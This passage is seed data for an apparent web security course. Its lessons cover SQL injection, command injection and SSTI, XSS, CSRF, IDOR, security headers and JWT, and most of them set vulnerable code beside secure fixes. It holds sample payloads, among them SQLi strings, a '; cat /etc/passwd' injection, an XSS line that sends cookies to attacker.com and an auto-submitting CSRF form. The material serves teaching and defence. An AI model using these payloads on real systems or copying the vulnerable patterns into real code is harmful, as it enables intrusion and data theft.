                        "<pre><code class='language-sql'>-- Vulnerable Code concatenation:\nquery = \"SELECT * FROM users WHERE username = '\" + user_input + \"' AND password = '\" + pass_input + \"'\"</code></pre>"
                        "<p>If an attacker submits <code>' OR 1=1 --</code> as the username, the resulting query executed by the database becomes:</p>"
                        "<pre><code class='language-sql'>SELECT * FROM users WHERE username = '' OR 1=1 --' AND password = '...'</code></pre>"
                        "<p>Because <code>1=1</code> is always true and <code>--</code> comments out the password verification, the database returns the first user record (typically the administrator), bypassing authentication completely.</p>"
                        "<h4>SQLi Subtypes</h4>"
                        "<ul>"
                        "  <li><strong>In-Band / Union-Based:</strong> Extracting data directly into the HTTP response using the <code>UNION SELECT</code> statement.</li>"
                        "  <li><strong>Inferential (Blind):</strong> Deducing data character-by-character by measuring true/false boolean response differences or database sleep delays (<code>SLEEP(5)</code>).</li>"
                        "  <li><strong>Out-of-Band:</strong> Triggering database DNS or SMB requests to an attacker-controlled listener.</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Vulnerable vs. Secure Implementation</h4>"
                        "<pre><code class='language-python'># ❌ VULNERABLE: Direct string interpolation into raw SQL\ncursor.execute(f\"SELECT * FROM accounts_user WHERE username = '{user_input}'\")\n\n# ✅ SECURE: Parameterized Query using DB-API placeholders\ncursor.execute(\"SELECT * FROM accounts_user WHERE username = %s\", [user_input])\n\n# ✅ SECURE: Django ORM automatically parameterizes queries\nuser = User.objects.filter(username=user_input).first()</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Interactive SQL Injection Lab Walkthrough</h4>"
                        "<p>In our CyberLab SQL Injection Sandbox:</p>"
                        "<ol>"
                        "  <li>Navigate to the Student Portal search bar.</li>"
                        "  <li>Submit search payload: <code>' UNION SELECT null, username, password, email FROM accounts_user --</code>.</li>"
                        "  <li>Observe the database dumping all user records into the search result table.</li>"
                        "  <li>Launch the associated practical lab below to practice remediation.</li>"
                        "</ol>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Blacklisting Keywords:</strong> Trying to filter out <code>SELECT</code>, <code>UNION</code>, or <code>--</code> with simple regex. Attackers bypass blacklist filters using mixed case (<code>uNiOn</code>) or URL encoding.</li>"
                        "  <li><strong>Trusting Non-Form Inputs:</strong> Assuming headers like <code>User-Agent</code> or cookies cannot contain SQL injection payloads.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Always use Parameterized Queries (Prepared Statements) or an Object-Relational Mapper (ORM).</li>"
                        "  <li>Enforce the Principle of Least Privilege on database connection accounts (no administrative DDL rights for web apps).</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>SQL Injection is completely eliminated when developers separate data from code using prepared statements and parameterized queries.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OWASP SQL Injection Prevention Cheat Sheet</li>"
                        "  <li>PortSwigger Web Security Academy: SQL Injection</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'sql-injection-lab',
                },
                {
                    'title': 'Command Injection & Server-Side Template Injection',
                    'short_desc': 'Analyze OS command injection via shell execution and SSTI template engine exploitation.',
                    'duration_mins': 30,
                    'difficulty': 'intermediate',
                    'type': 'text',
                    'learning_objectives': (
                        "Identify OS command injection vulnerabilities in backend code.\n"
                        "Understand the risk of subprocess execution with shell=True.\n"
                        "Analyze Server-Side Template Injection (SSTI) in template engines."
                    ),
                    'section_intro': (
                        "<p>Command injection occurs when server-side applications execute operating system shell commands concatenated with unvalidated user input. This allows an attacker to execute arbitrary bash or PowerShell commands directly on the host server.</p>"
                    ),
                    'section_explanation': (
                        "<h4>How Command Injection Occurs</h4>"
                        "<p>Consider a web utility that lets users ping a server:</p>"
                        "<pre><code class='language-python'># ❌ DANGEROUS: Concatenating input into shell command\nip = request.POST.get('target_ip')\nos.system(\"ping -c 2 \" + ip)</code></pre>"
                        "<p>If an attacker submits: <code>127.0.0.1; cat /etc/passwd</code>, the shell executes both the ping command and the cat command, leaking system accounts to the response.</p>"
                    ),
                    'section_examples': (
                        "<h4>Safe Subprocess Execution in Python</h4>"
                        "<pre><code class='language-python'>import subprocess\nimport ipaddress\n\ndef safe_ping(target_ip: str):\n    # 1. Validate that input is strictly a valid IP address\n    try:\n        valid_ip = str(ipaddress.ip_address(target_ip))\n    except ValueError:\n        return 'Error: Invalid IP address.'\n    \n    # 2. Execute without shell=True, passing arguments as a discrete list\n    cmd = ['ping', '-c', '2', valid_ip]\n    result = subprocess.run(cmd, capture_output=True, text=True, timeout=5)\n    return result.stdout</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>SSTI Vulnerability Demonstration</h4>"
                        "<p>In vulnerable template engines (Jinja2, Mako):</p>"
                        "<pre><code class='language-python'># ❌ VULNERABLE: Rendering raw string template with user input\nfrom jinja2 import Template\ntemplate = Template(\"Hello \" + user_input)\n\n# If user submits: {{ 7 * 7 }}\n# Output renders: Hello 49 (Proving template code execution)</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Using shell=True in Python Subprocesses:</strong> Passing a raw command string to <code>shell=True</code> invites shell metacharacter injection (<code>;</code>, <code>|</code>, <code>&</code>).</li>"
                        "  <li><strong>Marking Untrusted HTML as Safe:</strong> Using Django's <code>|safe</code> filter on user input.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Avoid invoking shell processes directly. Use native Python libraries instead of shell utilities (e.g. <code>ipaddress</code> or <code>socket</code> instead of <code>ping</code>).</li>"
                        "  <li>Always pass arguments to <code>subprocess.run</code> as a list with <code>shell=False</code>.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>Command injection and SSTI grant adversaries server-level code execution. Never invoke shell processes with unvalidated user input.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OWASP Command Injection Defense Cheat Sheet</li>"
                        "  <li>PortSwigger: Server-Side Template Injection</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                }
            ]
        },
        {
            'title': 'Module 2: Client-Side Attacks & Broken Access Controls',
            'description': 'Cross-Site Scripting (XSS), CSRF token defense, and Insecure Direct Object References (IDOR).',
            'sort_order': 2,
            'lessons': [
                {
                    'title': 'Cross-Site Scripting (XSS): Reflected, Stored & DOM',
                    'short_desc': 'Understand JavaScript injection, session cookie theft, and contextual output encoding.',
                    'duration_mins': 30,
                    'difficulty': 'intermediate',
                    'type': 'interactive',
                    'learning_objectives': (
                        "Differentiate Reflected, Stored, and DOM-based Cross-Site Scripting.\n"
                        "Analyze session cookie theft and keystroke logging payloads.\n"
                        "Implement contextual HTML output encoding and Content Security Policy (CSP)."
                    ),
                    'section_intro': (
                        "<p>Cross-Site Scripting (XSS) occurs when a web application includes unvalidated or unencoded user input in its generated HTML responses. The victim's web browser interprets the input as executable JavaScript, allowing the attacker to hijack sessions, deface pages, or perform actions on behalf of the user.</p>"
                    ),
                    'section_explanation': (
                        "<h4>The Three XSS Variants</h4>"
                        "<ul>"
                        "  <li><strong>Reflected XSS:</strong> The payload is embedded in an HTTP request (e.g. search query parameter <code>?q=&lt;script&gt;...&lt;/script&gt;</code>) and immediately reflected back in the immediate server response.</li>"
                        "  <li><strong>Stored (Persistent) XSS:</strong> The payload is saved in the database (e.g. in a comment, profile bio, or forum post) and executes every time any victim views the infected page.</li>"
                        "  <li><strong>DOM-based XSS:</strong> The vulnerability exists entirely in client-side JavaScript that writes untrusted input into the DOM (e.g. using <code>document.write()</code> or <code>innerHTML</code>).</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Contextual Output Encoding Defense in Python</h4>"
                        "<pre><code class='language-python'>import html\n\ndef render_user_comment(untrusted_comment: str) -> str:\n    # Encode HTML special characters (&, <, >, \", ')\n    safe_html = html.escape(untrusted_comment)\n    return f\"<div class='comment'>{safe_html}</div>\"\n\n# Malicious payload:\npayload = \"<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>\"\nprint(render_user_comment(payload))\n# Output: &lt;script&gt;fetch(&#x27;http://attacker.com/steal...&lt;/script&gt;</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Testing XSS in the CyberLab XSS Sandbox</h4>"
                        "<ol>"
                        "  <li>Open the CyberLab Cross-Site Scripting Practical Lab below.</li>"
                        "  <li>Submit a comment containing: <code>&lt;script&gt;alert(document.domain)&lt;/script&gt;</code>.</li>"
                        "  <li>Observe the pop-up modal proving execution context.</li>"
                        "  <li>Implement Django template auto-escaping to neutralize the payload.</li>"
                        "</ol>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Using innerHTML in JavaScript:</strong> Assigning user input directly to <code>element.innerHTML</code> instead of <code>element.textContent</code>.</li>"
                        "  <li><strong>Bypassing Auto-Escaping:</strong> Recklessly using <code>{{ content|safe }}</code> in Django templates.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Deploy a strict Content Security Policy (CSP) header: <code>default-src 'self'</code>.</li>"
                        "  <li>Set <code>HttpOnly</code> on all authentication cookies so JavaScript cannot access them even if an XSS flaw exists.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>XSS attacks execute in the victim's browser context. Combining contextual HTML escaping with HttpOnly cookies and a strict Content Security Policy provides robust defense.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OWASP Cross-Site Scripting (XSS) Prevention Cheat Sheet</li>"
                        "  <li>PortSwigger: Cross-site Scripting</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'xss-lab',
                },
                {
                    'title': 'Cross-Site Request Forgery (CSRF) & SameSite Protection',
                    'short_desc': 'Understand state-changing cross-site request attacks, anti-CSRF synchronizer tokens, and SameSite cookie defenses.',
                    'duration_mins': 25,
                    'difficulty': 'intermediate',
                    'type': 'text',
                    'learning_objectives': (
                        "Explain how CSRF exploits browser ambient credential transmission.\n"
                        "Understand Anti-CSRF Synchronizer Token patterns.\n"
                        "Configure SameSite cookie attributes and CSRF middleware in web frameworks."
                    ),
                    'section_intro': (
                        "<p>Cross-Site Request Forgery (CSRF) tricks an authenticated victim's web browser into executing an unwanted action on a trusted application where the user is currently authenticated. Browsers automatically attach stored session cookies with cross-site requests unless protected by anti-CSRF tokens.</p>"
                    ),
                    'section_explanation': (
                        "<h4>CSRF Attack Mechanism</h4>"
                        "<p>Suppose a bank transfer endpoint accepts: <code>POST /transfer/ (recipient=attacker&amount=1000)</code>. If an authenticated user visits a malicious website, the attacker's page can contain an auto-submitting form:</p>"
                        "<pre><code class='language-html'>&lt;form action=\"https://bank.et/transfer/\" method=\"POST\" id=\"exploit\"&gt;\n  &lt;input type=\"hidden\" name=\"recipient\" value=\"attacker_acc\" /&gt;\n  &lt;input type=\"hidden\" name=\"amount\" value=\"10000\" /&gt;\n&lt;/form&gt;\n&lt;script&gt;document.getElementById('exploit').submit();&lt;/script&gt;</code></pre>"
                        "<p>The victim's browser automatically sends their session cookie, and the bank processes the unauthorized transfer.</p>"
                        "<h4>The Synchronizer Token Pattern</h4>"
                        "<p>The application generates a cryptographically random, unpredictable token (CSRF token) tied to the user session. The server validates that every incoming POST, PUT, or DELETE request contains the matching token in a hidden form field or request header.</p>"
                    ),
                    'section_examples': (
                        "<h4>Django Anti-CSRF Protection</h4>"
                        "<pre><code class='language-html'>&lt;!-- In Django Templates, every POST form must include: --&gt;\n&lt;form method=\"POST\" action=\"/account/transfer/\"&gt;\n  {% csrf_token %}\n  &lt;input type=\"number\" name=\"amount\" /&gt;\n  &lt;button type=\"submit\"&gt;Send Funds&lt;/button&gt;\n&lt;/form&gt;</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>AJAX CSRF Token Header in JavaScript</h4>"
                        "<pre><code class='language-javascript'>// Attaching CSRF token to modern fetch requests\nconst csrfToken = document.querySelector('[name=csrfmiddlewaretoken]').value;\n\nfetch('/api/lessons/1/complete/', {\n  method: 'POST',\n  headers: {\n    'X-CSRFToken': csrfToken,\n    'Content-Type': 'application/json'\n  },\n  body: JSON.stringify({ action: 'toggle' })\n});</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Using GET for State Changes:</strong> Designing endpoints like <code>GET /user/delete?id=12</code>. GET requests should never alter database state.</li>"
                        "  <li><strong>Exempting Sensitive APIs:</strong> Using <code>@csrf_exempt</code> carelessly on endpoints that use cookie-based session authentication.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Always enforce CSRF middleware across all state-changing endpoints.</li>"
                        "  <li>Set <code>SameSite=Lax</code> or <code>SameSite=Strict</code> on all session cookies.</li>"
                    ),
                    'section_summary': (
                        "<p>CSRF attacks exploit browser ambient cookie transmission. Anti-CSRF tokens and SameSite cookie attributes ensure that only forms originating from your own site can submit transactions.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OWASP Cross-Site Request Forgery Prevention Cheat Sheet</li>"
                        "  <li>Django Documentation: Cross Site Request Forgery Protection</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'auth-security-lab',
                },
                {
                    'title': 'Insecure Direct Object References (IDOR) & Broken Access',
                    'short_desc': 'Analyze missing server-side authorization checks, object tampering, and tenant isolation.',
                    'duration_mins': 30,
                    'difficulty': 'intermediate',
                    'type': 'interactive',
                    'learning_objectives': (
                        "Define Insecure Direct Object References (IDOR) and Broken Object Level Authorization (BOLA).\n"
                        "Identify parameter tampering vulnerabilities in REST APIs and URLs.\n"
                        "Implement robust server-side ownership verification in database queries."
                    ),
                    'section_intro': (
                        "<p>Insecure Direct Object References (IDOR) occur when an application uses user-supplied input to access objects directly in a database or filesystem without verifying whether the requesting user has permission to access that specific record. It is currently ranked as the #1 threat in the OWASP API Security Top 10.</p>"
                    ),
                    'section_explanation': (
                        "<h4>How IDOR Manifests</h4>"
                        "<p>Suppose a student views their transcript at: <code>https://cyberlab.et/api/transcripts/1042/</code>.</p>"
                        "<p>A malicious student alters the URL parameter to <code>1043</code>. If the backend simply executes:</p>"
                        "<pre><code class='language-python'># ❌ VULNERABLE: Direct object fetch with NO ownership check\ntranscript = Transcript.objects.get(id=transcript_id)\nreturn JsonResponse(transcript.to_dict())</code></pre>"
                        "<p>The application returns Student 1043's confidential academic transcript. The developer verified that the user was logged in (Authentication), but completely neglected to verify whether they owned the record (Authorization).</p>"
                    ),
                    'section_examples': (
                        "<h4>Remediating IDOR in Django Views</h4>"
                        "<pre><code class='language-python'>from django.shortcuts import get_object_or_404\nfrom django.core.exceptions import PermissionDenied\n\n# ✅ SECURE PATTERN 1: Query scoped strictly to the authenticated user\ndef get_student_transcript(request, transcript_id):\n    transcript = get_object_or_404(Transcript, id=transcript_id, user=request.user)\n    return JsonResponse(transcript.to_dict())\n\n# ✅ SECURE PATTERN 2: Explicit object-level permission verification\ndef update_student_profile(request, profile_id):\n    profile = get_object_or_404(Profile, id=profile_id)\n    if profile.user != request.user and not request.user.is_staff:\n        raise PermissionDenied('Access denied: You do not own this resource.')\n    # Proceed with update...</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Testing IDOR in the CyberLab Sandbox</h4>"
                        "<ol>"
                        "  <li>Open the CyberLab IDOR and Access Control Lab below.</li>"
                        "  <li>Authenticate as user <code>student_a</code> and inspect your profile document ID (<code>doc_id=101</code>).</li>"
                        "  <li>Modify the document ID parameter in the request payload to <code>doc_id=102</code>.</li>"
                        "  <li>Observe the application blocking the request with HTTP 403 Forbidden once ownership validation is active.</li>"
                        "</ol>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Relying on Sequential Integer IDs:</strong> Using autoincrementing integers (1, 2, 3) makes it effortless for attackers to enumerate and scrape every record in the database.</li>"
                        "  <li><strong>Client-Side Hiding:</strong> Hiding edit buttons in HTML while leaving the backend API endpoint completely open to parameter tampering.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Always enforce server-side object ownership verification on every database query: <code>Model.objects.filter(id=obj_id, user=request.user)</code>.</li>"
                        "  <li>Use random UUIDs (Universally Unique Identifiers) instead of predictable sequential integer primary keys for public references.</li>"
                    ),
                    'section_summary': (
                        "<p>Authentication proves who you are; Authorization proves what you can touch. Every request that references a database object must verify server-side ownership before returning data.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OWASP API Security Top 10: API1:2023 Broken Object Level Authorization</li>"
                        "  <li>PortSwigger: Insecure Direct Object References</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'idor-lab',
                }
            ]
        },
        {
            'title': 'Module 3: Modern Web Defense & Security Headers',
            'description': 'Content Security Policy (CSP), HSTS, X-Frame-Options, and secure JWT token architectures.',
            'sort_order': 3,
            'lessons': [
                {
                    'title': 'HTTP Security Headers: CSP, HSTS & X-Frame-Options',
                    'short_desc': 'Harden browser defenses using Content Security Policy, HTTP Strict Transport Security, and anti-clickjacking.',
                    'duration_mins': 25,
                    'difficulty': 'intermediate',
                    'type': 'interactive',
                    'learning_objectives': (
                        "Construct and deploy Content Security Policy (CSP) directives.\n"
                        "Enforce HTTPS across all subdomains using HTTP Strict Transport Security (HSTS).\n"
                        "Prevent Clickjacking attacks using X-Frame-Options and CSP frame-ancestors."
                    ),
                    'section_intro': (
                        "<p>HTTP security headers instruct the victim's browser to activate powerful built-in security protections. By returning a handful of carefully configured headers, developers can completely mitigate entire classes of XSS, Clickjacking, and protocol downgrade attacks.</p>"
                    ),
                    'section_explanation': (
                        "<h4>The Essential Security Header Arsenal</h4>"
                        "<ul>"
                        "  <li><strong>Content-Security-Policy (CSP):</strong> Restricts where scripts, images, and styles can be loaded from. Disables inline scripts and eval() to neutralize XSS.</li>"
                        "  <li><strong>Strict-Transport-Security (HSTS):</strong> Forces browsers to connect exclusively over HTTPS, preventing SSL-stripping attacks.</li>"
                        "  <li><strong>X-Frame-Options / frame-ancestors:</strong> Forbids embedding the site inside an <code>&lt;iframe&gt;</code> on malicious domains, preventing Clickjacking.</li>"
                        "  <li><strong>X-Content-Type-Options: nosniff:</strong> Prevents MIME-type sniffing where images with embedded JavaScript are executed as scripts.</li>"
                        "  <li><strong>Referrer-Policy:</strong> Controls how much URL path data is leaked in the <code>Referer</code> header during outbound navigation.</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Complete Security Header Configuration in Nginx</h4>"
                        "<pre><code class='language-nginx'># Nginx Server Security Headers\nadd_header Content-Security-Policy \"default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none';\" always;\nadd_header Strict-Transport-Security \"max-age=31536000; includeSubDomains; preload\" always;\nadd_header X-Frame-Options \"DENY\" always;\nadd_header X-Content-Type-Options \"nosniff\" always;\nadd_header Referrer-Policy \"strict-origin-when-cross-origin\" always;</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Testing Security Headers with Curl</h4>"
                        "<pre><code class='language-bash'>$ curl -I https://cyberlab.et/\n# HTTP/2 200\n# content-security-policy: default-src 'self'; script-src 'self'\n# strict-transport-security: max-age=31536000; includeSubDomains\n# x-frame-options: DENY\n# x-content-type-options: nosniff</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Using 'unsafe-inline' in CSP:</strong> Including <code>script-src 'unsafe-inline'</code> in your CSP completely invalidates XSS protection.</li>"
                        "  <li><strong>Enabling HSTS without Testing:</strong> Setting HSTS before obtaining valid SSL certificates across all subdomains will break site access.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Deploy CSP initially with <code>Content-Security-Policy-Report-Only</code> and monitor violation reports before enforcing.</li>"
                        "  <li>Submit your domain to the Chrome HSTS Preload list (hstspreload.org).</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>HTTP security headers provide high-impact, low-overhead browser protections that neutralize XSS, clickjacking, and protocol downgrade attacks.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OWASP Secure Headers Project</li>"
                        "  <li>Mozilla Developer Network: Content Security Policy (CSP)</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'http-headers-lab',
                },
                {
                    'title': 'Secure Session Management & JWT Token Hardening',
                    'short_desc': 'JSON Web Tokens (JWT) signature verification, algorithm confusion flaws, and secure token lifecycle management.',
                    'duration_mins': 25,
                    'difficulty': 'intermediate',
                    'type': 'text',
                    'learning_objectives': (
                        "Inspect JWT structure: Header, Payload, and Signature.\n"
                        "Identify common JWT flaws (algorithm confusion, 'none' algorithm).\n"
                        "Architect secure token storage and refresh token rotation."
                    ),
                    'section_intro': (
                        "<p>JSON Web Tokens (JWT) are widely adopted for stateless authentication in single-page apps and microservices. However, implementation flaws—such as algorithm confusion or accepting unsigned tokens—can allow attackers to forge administrative tokens effortlessly.</p>"
                    ),
                    'section_explanation': (
                        "<h4>JWT Structure</h4>"
                        "<p>A JWT consists of three Base64URL-encoded strings separated by dots: <code>header.payload.signature</code>.</p>"
                        "<ul>"
                        "  <li><strong>Header:</strong> Specifies token type and cryptographic algorithm (e.g., <code>{\"alg\": \"HS256\", \"typ\": \"JWT\"}</code>).</li>"
                        "  <li><strong>Payload:</strong> Claims such as user ID, role, and expiration timestamp (<code>{\"sub\": \"1001\", \"role\": \"admin\", \"exp\": 1764000000}</code>).</li>"
                        "  <li><strong>Signature:</strong> Cryptographic HMAC or digital signature verifying that the header and payload have not been tampered with.</li>"
                        "</ul>"
                        "<h4>Common JWT Vulnerabilities</h4>"
                        "<ul>"
                        "  <li><strong>Algorithm Confusion:</strong> If a server expects an RS256 public-key signature but accepts HS256, an attacker can use the public key as an HMAC secret to forge arbitrary tokens.</li>"
                        "  <li><strong>The 'none' Algorithm:</strong> Vulnerable libraries accepting tokens with <code>{\"alg\": \"none\"}</code> without verifying any signature at all.</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Secure JWT Verification in Python (PyJWT)</h4>"
                        "<pre><code class='language-python'>import jwt\n\nSECRET_KEY = \"strong_enterprise_secret_key_2026\"\n\n# Secure Token Generation\ndef generate_user_token(user_id: int, role: str) -> str:\n    payload = {\n        \"sub\": user_id,\n        \"role\": role,\n        \"exp\": 1764000000\n    }\n    return jwt.encode(payload, SECRET_KEY, algorithm=\"HS256\")\n\n# Secure Token Verification (Explicitly enforcing algorithm!)\ndef verify_user_token(token_string: str) -> dict:\n    # CRITICAL: Always specify allowed algorithms explicitly\n    decoded = jwt.decode(token_string, SECRET_KEY, algorithms=[\"HS256\"])\n    return decoded</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Inspecting Token Claims</h4>"
                        "<pre><code class='language-bash'># Decoding JWT header and payload on the command line\n$ echo \"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOjEwMDEsInJvbGUiOiJzdHVkZW50In0\" | cut -d. -f2 | base64 -d\n# {\"sub\":1001,\"role\":\"student\"}</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Storing Sensitive Secrets in Payload:</strong> Placing user passwords or PII in JWT payloads. JWT payloads are only Base64-encoded, not encrypted.</li>"
                        "  <li><strong>Infinite Token Lifetimes:</strong> Issuing access tokens without short expiration windows (e.g. 15 minutes) and refresh token rotation.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Keep access tokens short-lived (15 minutes) and store them in HttpOnly cookies rather than localStorage.</li>"
                        "  <li>Explicitly whitelist the expected algorithm during verification (never allow the incoming token header to dictate the algorithm).</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>JSON Web Tokens enable scalable authentication, but implementations must strictly enforce cryptographic verification algorithms and secure cookie storage.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>RFC 7519: JSON Web Token (JWT) Specification</li>"
                        "  <li>OWASP JSON Web Token Cheat Sheet</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'auth-security-lab',
                }
            ]
        }
    ]
}
